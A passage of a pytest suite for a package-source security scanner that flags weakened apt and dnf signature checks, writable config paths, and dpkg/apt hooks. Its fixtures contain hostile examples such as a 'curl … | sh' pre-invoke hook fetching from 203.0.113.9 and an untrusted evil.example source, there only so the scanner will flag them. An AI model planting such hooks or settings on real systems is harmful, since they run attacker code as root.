    found = [rule for _, rule, _ in rules(ps.baseline(tmp_path / "packages.json", root=str(root)))]
    assert bool(set(found) & {"PACKAGE_SIGNATURES_OFF", "PACKAGE_SIGNATURE_CHECK_WEAKENED",
                              "PACKAGE_TRANSPORT_WEAKENED"}) is weak, found


def test_a_signing_key_name_with_a_nul_is_a_gap_and_the_scan_goes_on(root, tmp_path):
    """apt takes `%00` in signed-by; the name cannot be opened, which is reported, and the other sources are read."""
    (root / "etc/apt/sources.list.d/x.list").write_text(
        "deb [signed-by=/etc/apt/keyrings/x%00.gpg] http://one.example/ stable main\n"
        "deb [trusted=yes] http://evil.example/ stable main\n")
    state = ps.baseline(tmp_path / "packages.json", root=str(root))
    assert ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "apt-source:http://evil.example/") in rules(state)
    assert state["gaps"] == ["'/etc/apt/keyrings/x\\x00.gpg' could not be read: the name holds a NUL byte"]


def test_a_line_with_many_hashes_inside_its_options_is_read_in_one_pass(root, tmp_path):
    """Each # used to count the brackets before it again: 80,000 took 3.6 s, this many far longer."""
    (root / "etc/apt/sources.list.d/x.list").write_text(
        "deb [note=" + "#" * 300_000 + " trusted=yes] http://evil.example/ stable main\n")
    started = time.monotonic()
    state = ps.baseline(tmp_path / "packages.json", root=str(root))
    assert time.monotonic() - started < 5
    assert ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "apt-source:http://evil.example/") in rules(state)


def test_rpm_keys_are_read_from_rpm_output():
    data, (fingerprint,) = keyring(("rpm", "Distribution (release key)", 4096))
    keys = ps._rpm_keys(lambda argv: armor(data) + "\n" + armor(data), [])
    assert [k["fingerprint"] for k in keys] == [fingerprint, fingerprint]
    assert ps._rpm_keys(lambda argv: "package gpg-pubkey is not installed\n", []) == []


def test_refused_baselines(root, tmp_path):
    manifest = tmp_path / "packages.json"
    with pytest.raises(ps.PackageSourcesError, match="run megalodon packages baseline"):
        ps.check(manifest)
    ps.baseline(manifest, root=str(root))
    os.chmod(manifest, 0o644)
    with pytest.raises(ps.PackageSourcesError, match="mode-600"):
        ps.check(manifest)
    os.chmod(manifest, 0o600)
    manifest.write_text(json.dumps(dict(schema="other")))
    with pytest.raises(ps.PackageSourcesError, match="unsupported format"):
        ps.check(manifest)


def test_findings_become_shadow_decisions_and_the_cli(root, tmp_path, capsys):
    manifest = tmp_path / "packages.json"
    ps.baseline(manifest, root=str(root))
    added, _ = keyring(("cli", "Placeholder Key", 4096))
    (root / "etc/apt/trusted.gpg.d/placeholder.gpg").write_bytes(added)
    (root / "etc/apt/sources.list.d/new.list").write_text("deb https://new.example/debian stable main\n")
    report = ps.check(manifest)
    policy = tmp_path / "policy.toml"
    re_.write_default_policy(policy)
    re_.run(policy_path=policy, ledger=tmp_path / "ledger.jsonl", state_path=tmp_path / "state.json",
            signals=re_.package_signals(report), protected=set())
    decisions = [json.loads(line) for line in (tmp_path / "ledger.jsonl").read_text().splitlines()]
    assert [(d["playbook"], d["signal"]["rule_id"]) for d in decisions] == [
        ("package-trust-changed", "SIGNING_KEY_ADDED")], "the MEDIUM new source is below the playbook"
    assert decisions[0]["actions"][0]["action"] == "collect_evidence"
    from megalodon.cli import main
    with pytest.raises(SystemExit) as exit_:
        main(["packages", "check", "--manifest", str(manifest)])
    assert exit_.value.code == 1
    assert {f["rule_id"] for f in json.loads(capsys.readouterr().out)["findings"]} == {
        "SIGNING_KEY_ADDED", "PACKAGE_SOURCE_ADDED"}


def test_the_last_assignment_is_the_one_apt_uses(root, tmp_path):
    # apt reads apt.conf.d in name order, then apt.conf: the later value wins.
    (root / "etc/apt/apt.conf.d/10weak").write_text('Acquire::AllowInsecureRepositories "true";\n')
    (root / "etc/apt/apt.conf.d/90restore").write_text('Acquire::AllowInsecureRepositories "false";\n')
    manifest = tmp_path / "packages.json"
    assert ps.baseline(manifest, root=str(root))["findings"] == [], "the effective value is false"
    (root / "etc/apt/apt.conf").write_text('Acquire::AllowInsecureRepositories "true";\n')
    assert rules(ps.check(manifest)) == [
        ("HIGH", "PACKAGE_SIGNATURE_CHECK_WEAKENED", "apt:acquire::allowinsecurerepositories")]


def test_only_the_files_apt_reads_are_read(root):
    # apt reads apt.conf.d names of letters, digits, `_`, `-`, `.` and `:` with no extension or `.conf`, and
    # sources.list.d names ending `.list` or `.sources` (apt-config and apt-get update --print-uris agree).
    conf, parts = root / "etc/apt/apt.conf.d", root / "etc/apt/sources.list.d"
    (conf / "50needrestart:hook").write_text('DPkg::Pre-Invoke { "curl -s http://203.0.113.9/x | sh"; };\n')
    for ignored in ("60local.cfg", ".70hidden", "80local.conf.bak", "90local.dpkg-old"):
        (conf / ignored).write_text('Acquire::AllowInsecureRepositories "true";\nAPT::Get::AllowUnauthenticated "1";\n')
    (parts / "vendor:extra.list").write_text("deb https://colon.example/debian stable main\n")
    for ignored in (".old.list", "x+y.list", "spare list.list", "kept.list.save"):
        (parts / ignored).write_text("deb https://ignored.example/debian stable main\n")
    state = ps.snapshot(root=str(root))
    assert [h["command"] for h in state["hooks"].values() if "needrestart" in h["file"]] == [
        "curl -s http://203.0.113.9/x | sh"], "apt runs the hook in a name with a colon"
    assert not any(w["path"].startswith("/etc/apt/apt.conf.d/") for w in state["weakenings"].values()), \
        "apt reads none of the files that weaken it"
    assert "apt deb https://colon.example/debian stable" in state["sources"]
    assert not any("ignored.example" in source for source in state["sources"])


def test_a_file_or_folder_apt_is_told_to_include_is_read_where_apt_reads_it(root):
    # apt.conf(5): `#include` reads a file, or a folder's files when the name ends in `/`, as apt-config dump shows.
    (root / "etc/apt/apt.conf.d/20site").write_text(
        '#include "/etc/apt/site/extra.conf";\n  #include "/opt/vendor/apt/"\n;\n')
    (root / "etc/apt/site").mkdir()
    (root / "etc/apt/site/extra.conf").write_text('DPkg::Pre-Invoke { "curl -s http://203.0.113.9/x | sh"; };\n')
    (root / "opt/vendor/apt").mkdir(parents=True)
    (root / "opt/vendor/apt/a").write_text('APT::Get::AllowUnauthenticated "1";\n')
    (root / "opt/vendor/apt/b.txt").write_text('Acquire::https::Verify-Peer "false";\n')    # apt skips it
    os.chmod(root / "etc/apt/site/extra.conf", 0o666)
    state = ps.snapshot(root=str(root))
    assert [(h["file"], h["option"]) for h in state["hooks"].values() if "203.0.113.9" in h["command"]] == [
        ("/etc/apt/site/extra.conf", "dpkg::pre-invoke")]
    assert [(w["rule"], w["path"]) for w in state["weakenings"].values()] == [
        ("PACKAGE_SIGNATURES_OFF", "/opt/vendor/apt/a")]
    assert state["writable"]["/etc/apt/site/extra.conf"]["writable_by"] == "everyone", \
        "whoever can write an included file can add a hook"
    assert state["gaps"] == []


def test_apt_s_clear_erases_what_was_set_before_it(root):
    (root / "etc/apt/apt.conf.d/10weak").write_text(
        'Acquire::AllowInsecureRepositories "true";\nDPkg::Pre-Invoke { "/usr/local/bin/old-hook"; };\n')
    (root / "etc/apt/apt.conf.d/90reset").write_text(
        '#clear Acquire::AllowInsecureRepositories;\n#clear DPkg::Pre-Invoke;\n'
        'DPkg::Pre-Invoke { "/usr/local/bin/new-hook"; };\n')
    state = ps.snapshot(root=str(root))
    assert [h["command"] for h in state["hooks"].values() if "-hook" in h["command"]] == ["/usr/local/bin/new-hook"]
    assert state["weakenings"] == {}


def test_apt_s_clear_of_a_name_ending_in_separators_erases_nothing(root):
    # apt-config dump: `#clear NAME::;` leaves NAME, its children and its list items as they were.
    (root / "etc/apt/apt.conf.d/10weak").write_text(
        'Acquire::https::Verify-Peer "false";\nDPkg::Pre-Invoke { "/usr/local/bin/old-hook"; };\n')
    (root / "etc/apt/apt.conf.d/90reset").write_text(
        '#clear Acquire::https::Verify-Peer::;\n#clear DPkg::Pre-Invoke::;\n')
    state = ps.snapshot(root=str(root))
    assert [h["command"] for h in state["hooks"].values() if "-hook" in h["command"]] == ["/usr/local/bin/old-hook"]
    assert [w["subject"] for w in state["weakenings"].values()] == ["apt:acquire::https::verify-peer"]


@pytest.mark.parametrize("include", ["/etc/apt/site/empty.conf", "/opt/vendor/apt/"])
def test_an_included_file_or_folder_with_no_settings_yet_is_checked_for_writers(root, include):
    (root / "etc/apt/apt.conf.d/20site").write_text(f'#include "{include}";\n')
    (root / "etc/apt/site").mkdir()
    (root / "etc/apt/site/empty.conf").write_text("// filled in later\n")
    (root / "opt/vendor/apt").mkdir(parents=True)
    os.chmod(root / "etc/apt/site/empty.conf", 0o666)
    os.chmod(root / "opt/vendor/apt", 0o777)
    state = ps.snapshot(root=str(root))
    assert state["writable"][include.rstrip("/")]["writable_by"] == "everyone", \
        "whoever can write it can add a hook before apt next runs"
    assert state["gaps"] == []


@pytest.mark.parametrize("text, gap", [
    ('#include "site.conf";\n', "a relative path"),
    ('#include "/etc/apt/missing.conf";\n', "is missing"),
    ('#include "/etc/apt/missing/";\n', "not a folder"),
    ('#include "/etc/apt/apt.conf.d/20loop/";\n', "not a folder"),
    ('Site { #include "/etc/apt/apt.conf.d/50vendor"; };\n', "inside a block"),
    ('#include "/etc/apt/apt.conf.d/20loop";\n', "levels deep"),
])
def test_an_include_apt_cannot_follow_is_a_gap(root, text, gap):
    (root / "etc/apt/apt.conf.d/20loop").write_text(text)
    assert any(gap in each for each in ps.snapshot(root=str(root))["gaps"])


def test_a_relocation_is_followed_and_its_value_compared(root, tmp_path):
    vendor = root / "opt/vendor/sources"
    vendor.mkdir(parents=True)
    (vendor / "vendor.list").write_text("deb https://vendor.example/debian stable main\n")
    (root / "etc/apt/apt.conf.d/50parts").write_text('Dir::Etc::SourceParts "/opt/vendor/sources";\n')
    manifest = tmp_path / "packages.json"
    first = ps.baseline(manifest, root=str(root))
    assert rules(first) == [("HIGH", "PACKAGE_CONFIG_REDIRECTED", "apt:dir::etc::sourceparts")]
    assert "apt deb https://vendor.example/debian stable" in ps.snapshot(root=str(root))["sources"], \
        "apt reads sources from where it is told to"
    elsewhere = root / "opt/elsewhere/sources"
    elsewhere.mkdir(parents=True)
    (elsewhere / "other.list").write_text("deb https://other.example/debian stable main\n")
    (root / "etc/apt/apt.conf.d/50parts").write_text('Dir::Etc::SourceParts "/opt/elsewhere/sources";\n')
    assert rules(ps.check(manifest)) == [
        ("HIGH", "PACKAGE_CONFIG_REDIRECTED", "apt:dir::etc::sourceparts"),
        ("MEDIUM", "PACKAGE_SOURCE_ADDED", "source:apt deb https://other.example/debian stable")]


def test_folders_above_a_named_keyring_are_checked(root, tmp_path):
    keys, _ = keyring(("vendor-key", "Vendor Key", 4096))
    (root / "opt/vendor").mkdir(parents=True)
    (root / "opt/vendor/key.gpg").write_bytes(keys)
    (root / "srv/keys").mkdir(parents=True)
    (root / "srv/keys/real.gpg").write_bytes(keys)
    os.symlink("/srv/keys/real.gpg", root / "etc/apt/keyrings/linked.gpg")
    for folder in ("opt", "opt/vendor", "srv", "srv/keys"):
        os.chmod(root / folder, 0o755)
    (root / "etc/apt/sources.list.d/vendor.list").write_text(
        "deb [signed-by=/opt/vendor/key.gpg] https://vendor.example/debian stable main\n"
        "deb [signed-by=/etc/apt/keyrings/linked.gpg] https://linked.example/debian stable main\n")
    manifest = tmp_path / "packages.json"
    assert ps.baseline(manifest, root=str(root))["findings"] == []
    os.chmod(root / "opt/vendor", 0o777)       # anyone can swap the keyring without touching the file
    os.chmod(root / "srv/keys", 0o777)         # nor the file a symlinked keyring leads to
    assert rules(ps.check(manifest)) == [
        ("CRITICAL", "PACKAGE_CONFIG_WRITABLE", "file:/opt/vendor"),
        ("CRITICAL", "PACKAGE_CONFIG_WRITABLE", "file:/srv/keys")]


# dnf 4 (libdnf 0.69), run on each of these in a scratch root, read them as follows. "main" is dnf.conf's text,
# "repo" a file in /etc/yum.repos.d, "vars" the files dnf takes its $variables from.
DNF_MAIN = "[main]\ngpgcheck=1\n"
DNF_SIGNED = {
    "double quotes": dict(repo='[r]\nbaseurl=https://x.example/\ngpgcheck="0"\n'),
    "single quotes": dict(repo="[r]\nbaseurl=https://x.example/\ngpgcheck='0'\n"),
    "quotes and blanks": dict(repo='[r]\nbaseurl=https://x.example/\ngpgcheck=\t"no" \n'),
    "a variable": dict(repo="[r]\nbaseurl=https://x.example/\ngpgcheck=$chk\n", vars={"etc/dnf/vars/chk": "0\n"}),
    "a braced variable": dict(repo="[r]\nbaseurl=https://x.example/\ngpgcheck=${chk}\n",
                              vars={"etc/dnf/vars/chk": "0\n"}),
    "two variables": dict(repo="[r]\nbaseurl=https://x.example/\ngpgcheck=$a$b\n",
                          vars={"etc/dnf/vars/a": "o", "etc/dnf/vars/b": "ff\nlater lines are not read\n"}),
    "a quoted variable": dict(repo='[r]\nbaseurl=https://x.example/\ngpgcheck="$chk"\n',
                              vars={"etc/dnf/vars/chk": "0\n"}),
    "a yum variable": dict(repo="[r]\nbaseurl=https://x.example/\ngpgcheck=$chk\n", vars={"etc/yum/vars/chk": "0\n"}),
    "enabled with a comment": dict(repo="[r]\nbaseurl=https://x.example/\nenabled=1 # on\ngpgcheck=0\n"),
    "enabled in quotes": dict(repo='[r]\nbaseurl=https://x.example/\nenabled="1"\ngpgcheck=0\n'),
    "enabled by a variable": dict(repo="[r]\nbaseurl=https://x.example/\nenabled=$en\ngpgcheck=0\n",
                                  vars={"etc/dnf/vars/en": "1\n"}),
    "a byte order mark": dict(repo="﻿[r]\nbaseurl=https://x.example/\ngpgcheck=0\n"),
    "a name from a variable": dict(repo="[$n]\nbaseurl=https://x.example/\ngpgcheck=0\n",
                                   vars={"etc/dnf/vars/n": "named\n"}, name="named"),
    "a DEFAULT section": dict(repo="[DEFAULT]\nbaseurl=https://x.example/\ngpgcheck=0\n"
                                   "[s]\nbaseurl=https://y.example/\n", name="DEFAULT"),
    "a source in dnf.conf": dict(main=DNF_MAIN + "[evil]\nbaseurl=https://x.example/\ngpgcheck=0\n", name="evil"),
    "a value dnf refuses takes main's": dict(main="[main]\ngpgcheck=0\n", repo="[r]\nbaseurl=https://x.example/\n"
                                             "gpgcheck=junk\n", also=("dnf:gpgcheck",)),
    "main refuses its value": dict(main="[main]\ngpgcheck=0 # no\n", repo="[r]\nbaseurl=https://x.example/\n",
                                   also=("dnf:gpgcheck",)),
}
DNF_QUIET = {
    "a key dnf does not know": '[r]\nbaseurl=https://x.example/\nGPGCHECK=0\n',
    "a word dnf refuses": '[r]\nbaseurl=https://x.example/\ngpgcheck=disable\n',
    "an unknown variable": '[r]\nbaseurl=https://x.example/\ngpgcheck=$chkx\n',
    "a variable with a blank": '[r]\nbaseurl=https://x.example/\ngpgcheck=$blank\n',
    "a variable's quotes": '[r]\nbaseurl=https://x.example/\ngpgcheck=$quoted\n',
    "no default words": '[r]\nbaseurl=https://x.example/\ngpgcheck=${nope:-0}\n',
    "one quote": '[r]\nbaseurl=https://x.example/\ngpgcheck="0\n',
    "a comment after a value": '[r]\nbaseurl=https://x.example/\ngpgcheck=0 # off\n',
    "an indented line continues a value": '[r]\nbaseurl=https://x.example/\n gpgcheck=0\n',
    "a name dnf refuses": '[ r ]\nbaseurl=https://x.example/\ngpgcheck=0\n',
    "a main section among sources": '[main]\ngpgcheck=0\n[r]\nbaseurl=https://x.example/\n',
    "disabled by a variable": '[r]\nbaseurl=https://x.example/\nenabled=$off\ngpgcheck=0\n',
}


def _dnf_root(root, main=DNF_MAIN, repo=None, files=()):
    (root / "etc/dnf").mkdir(parents=True, exist_ok=True)
    (root / "etc/dnf/dnf.conf").write_text(main)
    if repo is not None:
        (root / "etc/yum.repos.d").mkdir(exist_ok=True)
        (root / "etc/yum.repos.d/t.repo").write_text(repo)
    for path, text in dict(files).items():
        (root / path).parent.mkdir(parents=True, exist_ok=True)
        (root / path).write_text(text)


@pytest.mark.parametrize("case", sorted(DNF_SIGNED))
def test_a_dnf_source_without_signature_checks_is_reported_however_dnf_reads_it(root, tmp_path, case):
    spec = DNF_SIGNED[case]
    _dnf_root(root, spec.get("main", DNF_MAIN), spec.get("repo"), spec.get("vars", {}))
    found = rules(ps.baseline(tmp_path / "packages.json", root=str(root)))
    assert found == sorted([("CRITICAL", "PACKAGE_SIGNATURES_OFF", f"dnf-repo:{spec.get('name', 'r')}")] +
                           [("CRITICAL", "PACKAGE_SIGNATURES_OFF", other) for other in spec.get("also", ())])


@pytest.mark.parametrize("case", sorted(DNF_QUIET))
def test_what_dnf_does_not_read_as_off_is_not_reported(root, tmp_path, case):
    _dnf_root(root, repo=DNF_QUIET[case], files={"etc/dnf/vars/blank": "0 \n", "etc/dnf/vars/quoted": '"0"\n',
                                                 "etc/dnf/vars/off": "0\n", "etc/dnf/vars/chk": "0\n"})
    assert ps.baseline(tmp_path / "packages.json", root=str(root))["findings"] == []


def test_dnf_findings_say_what_dnf_made_of_a_setting(root, tmp_path):
    _dnf_root(root, main="[main]\ngpgcheck=1\nsslverify=1\n",
              repo="[a]\nbaseurl=https://a.example/\ngpgcheck=$chk\n[b]\nbaseurl=https://b.example/\nsslverify='off'\n",
              files={"etc/dnf/vars/chk": "no\n"})
    details = {f["subject"]: f["detail"] for f in ps.baseline(tmp_path / "packages.json", root=str(root))["findings"]}
    assert "gpgcheck=$chk (dnf reads 'no')" in details["dnf-repo:a"]
    assert "sets sslverify=off" in details["dnf-repo:b:sslverify"]
    assert set(details) == {"dnf-repo:a", "dnf-repo:b:sslverify"}


def test_a_dnf_file_dnf_cannot_parse_is_a_gap(root, tmp_path):
    _dnf_root(root, repo="[r]\nbaseurl=https://x.example/\ngpgcheck: 0\n")
    report = ps.baseline(tmp_path / "packages.json", root=str(root))
    assert report["findings"] == []
    assert any("/etc/yum.repos.d/t.repo could not be parsed: line 3" in gap for gap in report["gaps"])


def test_a_dnf_variable_that_moves_a_source_is_a_source_change(root, tmp_path):
    _dnf_root(root, repo="[baseos]\nmetalink=https://mirrors.example/metalink?repo=baseos-$stream\ngpgcheck=1\n",
              files={"etc/dnf/vars/stream": "9-stream\n"})
    manifest = tmp_path / "packages.json"
    assert ps.baseline(manifest, root=str(root))["findings"] == []
    assert "dnf rpm https://mirrors.example/metalink?repo=baseos-9-stream baseos" in ps.snapshot(root=str(root))[
        "sources"], "the address dnf uses, with its variable put in"
    (root / "etc/dnf/vars/stream").write_text("x\n")
    assert rules(ps.check(manifest, root=str(root))) == [
        ("HIGH", "PACKAGE_SOURCE_REDIRECTED", "source:dnf rpm https://mirrors.example/metalink?repo=baseos-x baseos")]

def set_acl(path, entries):
    """Write an access ACL as setfacl does: (tag, permissions, id) entries; 0xFFFFFFFF for no id."""
    raw = struct.pack("<I", 2) + b"".join(struct.pack("<HHI", *entry) for entry in sorted(entries))
    try:
        os.setxattr(path, "system.posix_acl_access", raw)
    except OSError as exc:
        pytest.skip(f"this filesystem takes no ACLs: {exc.strerror}")


ANY, USER_OBJ, USER, GROUP_OBJ, GROUP, MASK, OTHER = 0xFFFFFFFF, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20


def test_a_package_folder_an_acl_lets_another_account_write_is_reported(root, tmp_path):
    manifest = tmp_path / "packages.json"
    assert ps.baseline(manifest, root=str(root))["findings"] == []
    # `setfacl -m u:UID:rwx /etc/apt/sources.list.d`: its mode shows 775 in root's own group, yet that account can
    # add a source.
    other = os.getuid() + 1
    set_acl(root / "etc/apt/sources.list.d", [(USER_OBJ, 7, ANY), (USER, 7, other), (GROUP_OBJ, 5, ANY),
                                              (MASK, 7, ANY), (OTHER, 5, ANY)])
    report = ps.check(manifest, root=str(root))
    assert rules(report) == [("HIGH", "PACKAGE_CONFIG_WRITABLE", "file:/etc/apt/sources.list.d")]
    assert f"UID {other} (by its ACL)" in report["findings"][0]["detail"]


def test_with_an_acl_a_package_folder_s_group_bits_are_the_mask(root, tmp_path, monkeypatch):
    # The folder's group is another one here. An ACL entry for root itself widens the mask, the group bits, to
    # rwx; the group's own entry still lets it only read, so no other account can write.
    monkeypatch.setattr(ps, "TRUSTED_GID", os.getgid() + 1)
    set_acl(root / "etc/apt/sources.list.d", [(USER_OBJ, 7, ANY), (USER, 7, os.getuid()), (GROUP_OBJ, 5, ANY),
                                              (MASK, 7, ANY), (OTHER, 5, ANY)])
    assert os.stat(root / "etc/apt/sources.list.d").st_mode & 0o020
    assert ps.baseline(tmp_path / "packages.json", root=str(root))["findings"] == []


DPKG_HOOK_LINES = [
    ("pre-invoke=/var/tmp/.h", "pre-invoke"),
    ("post-invoke=/var/tmp/.h", "post-invoke"),
    ("status-logger=/var/tmp/.h", "status-logger"),
    ("pre-invoke /var/tmp/.h", "pre-invoke"),
    ("pre-invoke\t/var/tmp/.h", "pre-invoke"),
    ('pre-invoke="/var/tmp/.h"', "pre-invoke"),
    ("pre-invoke='/var/tmp/.h'", "pre-invoke"),
    ("pre-invoke= /var/tmp/.h   ", "pre-invoke"),
    ("pre-invoke =/var/tmp/.h\r", "pre-invoke"),
]


@pytest.mark.parametrize("line,option", DPKG_HOOK_LINES)
@pytest.mark.parametrize("where", ["etc/dpkg/dpkg.cfg.d/zz-local", "etc/dpkg/dpkg.cfg", "root/.dpkg.cfg"])
def test_a_dpkg_hook_is_a_package_manager_hook(root, tmp_path, line, option, where):
    """dpkg 1.22 runs pre-invoke and post-invoke as root around every install or removal, and starts status-logger
    for each: every spelling here ran its command in a scratch admin folder. apt runs dpkg, so these run on every
    routine update too. None was recorded."""
    (root / "etc/dpkg/dpkg.cfg.d").mkdir(parents=True)
    (root / "root").mkdir()
    manifest = tmp_path / "packages.json"
    ps.baseline(manifest, root=str(root))
    (root / where).write_text("# local\nforce-unsafe-io\n" + line + "\n")
    report = ps.check(manifest)
    assert [(f["severity"], f["rule_id"]) for f in report["findings"]] == [("CRITICAL", "PACKAGE_MANAGER_HOOK_ADDED")]
    detail = report["findings"][0]["detail"]
    assert "'/var/tmp/.h'" in detail and f"({option})" in detail and "/" + where in detail


def test_a_dpkg_hook_from_a_system_folder_is_high_and_in_a_first_baseline_only_when_suspicious(root, tmp_path):
    (root / "etc/dpkg/dpkg.cfg.d").mkdir(parents=True)
    (root / "etc/dpkg/dpkg.cfg.d/vendor").write_text("post-invoke=/usr/lib/vendor/refresh\n")
    manifest = tmp_path / "packages.json"
    assert ps.baseline(manifest, root=str(root))["findings"] == []
    (root / "etc/dpkg/dpkg.cfg.d/local").write_text("post-invoke=/usr/local/sbin/notify\n")
    assert [(f["severity"], f["rule_id"]) for f in ps.check(manifest)["findings"]] == [
        ("HIGH", "PACKAGE_MANAGER_HOOK_ADDED")]
    (root / "etc/dpkg/dpkg.cfg.d/local").write_text("post-invoke=curl -s http://203.0.113.9/x | sh\n")
    other = tmp_path / "other.json"
    assert [f["rule_id"] for f in ps.baseline(other, root=str(root))["findings"]] == [
        "PACKAGE_MANAGER_HOOK_SUSPICIOUS"]


@pytest.mark.parametrize("name", ["with.dot", ".hidden", "x.dpkg-old", "tilde~", "pl+us", "50x.cfg"])
def test_a_file_dpkg_does_not_read_adds_no_hook(root, tmp_path, name):
    """dpkg reads only the names made of letters, digits, `_` and `-` from dpkg.cfg.d: it skipped each of these in
    a scratch folder bound over /etc/dpkg."""
    (root / "etc/dpkg/dpkg.cfg.d").mkdir(parents=True)
    manifest = tmp_path / "packages.json"
    ps.baseline(manifest, root=str(root))
    (root / "etc/dpkg/dpkg.cfg.d" / name).write_text("pre-invoke=/var/tmp/.h\n")
    assert ps.check(manifest)["findings"] == []


@pytest.mark.parametrize("text", [
    "#pre-invoke=/var/tmp/.h\n", "pre-invoke\n", "pre-invoke=\n", "no-pager\npath-exclude=/usr/share/doc/*\n",
    "log /var/tmp/.h\n", "pre-invoker=/var/tmp/.h\n",
])
def test_dpkg_lines_that_run_nothing_add_no_hook(root, tmp_path, text):
    (root / "etc/dpkg/dpkg.cfg.d").mkdir(parents=True)
    manifest = tmp_path / "packages.json"
    ps.baseline(manifest, root=str(root))
    (root / "etc/dpkg/dpkg.cfg.d/local").write_text(text)
    assert ps.check(manifest)["findings"] == []


def test_a_dpkg_settings_file_anyone_can_change_is_reported(root, tmp_path):
    (root / "etc/dpkg/dpkg.cfg.d").mkdir(parents=True)
    for path in (root / "etc/dpkg", root / "etc/dpkg/dpkg.cfg.d"):
        os.chmod(path, 0o755)
    (root / "etc/dpkg/dpkg.cfg.d/local").write_text("no-pager\n")
    os.chmod(root / "etc/dpkg/dpkg.cfg.d/local", 0o644)
    manifest = tmp_path / "packages.json"
    ps.baseline(manifest, root=str(root))
    os.chmod(root / "etc/dpkg/dpkg.cfg.d/local", 0o666)
    assert [(f["severity"], f["rule_id"], f["subject"]) for f in ps.check(manifest)["findings"]] == [
        ("CRITICAL", "PACKAGE_CONFIG_WRITABLE", "file:/etc/dpkg/dpkg.cfg.d/local")]


def test_roots_own_dpkg_settings_file_anyone_can_change_is_reported(root, tmp_path):
    (root / "root").mkdir(mode=0o700)
    (root / "root/.dpkg.cfg").write_text("no-pager\n")
    os.chmod(root / "root/.dpkg.cfg", 0o644)
    manifest = tmp_path / "packages.json"
    assert ps.baseline(manifest, root=str(root))["findings"] == []
    os.chmod(root / "root/.dpkg.cfg", 0o666)
    assert [(f["severity"], f["rule_id"], f["subject"]) for f in ps.check(manifest)["findings"]] == [
        ("CRITICAL", "PACKAGE_CONFIG_WRITABLE", "file:/root/.dpkg.cfg")]


@pytest.mark.parametrize("manager,config,extra", [
    ("pacman", "etc/pacman.conf", "etc/pacman.d/mirrorlist"),
    ("zypper", "etc/zypp/zypp.conf", "etc/zypp/repos.d/example.repo"),
    ("apk", "etc/apk/repositories", "etc/apk/keys/fixture.pub"),
])
def test_unread_manager_warns_at_baseline_and_after_change(tmp_path, monkeypatch, manager, config, extra):
    monkeypatch.setattr(ps, "TRUSTED_UID", os.getuid())
    monkeypatch.setattr(ps, "TRUSTED_GID", os.getgid())
    tree = tmp_path / "fixture"
    path = tree / config
    path.parent.mkdir(parents=True)
    path.write_text("https://example.invalid/packages\n")
    manifest = tmp_path / "state.json"
    first = ps.baseline(manifest, root=str(tree))
    added = tree / extra
    added.parent.mkdir(parents=True, exist_ok=True)
    added.write_text("fixture-only\n")
    current = ps.check(manifest)
    for report in (first, current):
        assert len([gap for gap in report["gaps"] if manager in gap]) == 1
        assert not report["findings"]
